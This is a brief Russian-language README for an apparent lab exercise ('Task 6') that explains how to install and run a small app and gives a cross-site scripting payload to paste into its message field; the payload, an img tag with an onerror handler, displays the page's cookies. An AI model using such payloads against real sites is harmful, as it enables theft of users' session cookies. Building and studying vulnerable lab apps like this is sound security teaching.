# Исходный код из Задания 6


## Быстрый запуск

```
pip install -r requirements.txt
```

## Запуск

python app.py runserver


## Полезная нагрузка (payload)

Ввести в поле "Введите сообщение..." и отправить:

```
<img src=x onerror="alert('XSS: ' + document.cookie)">
```

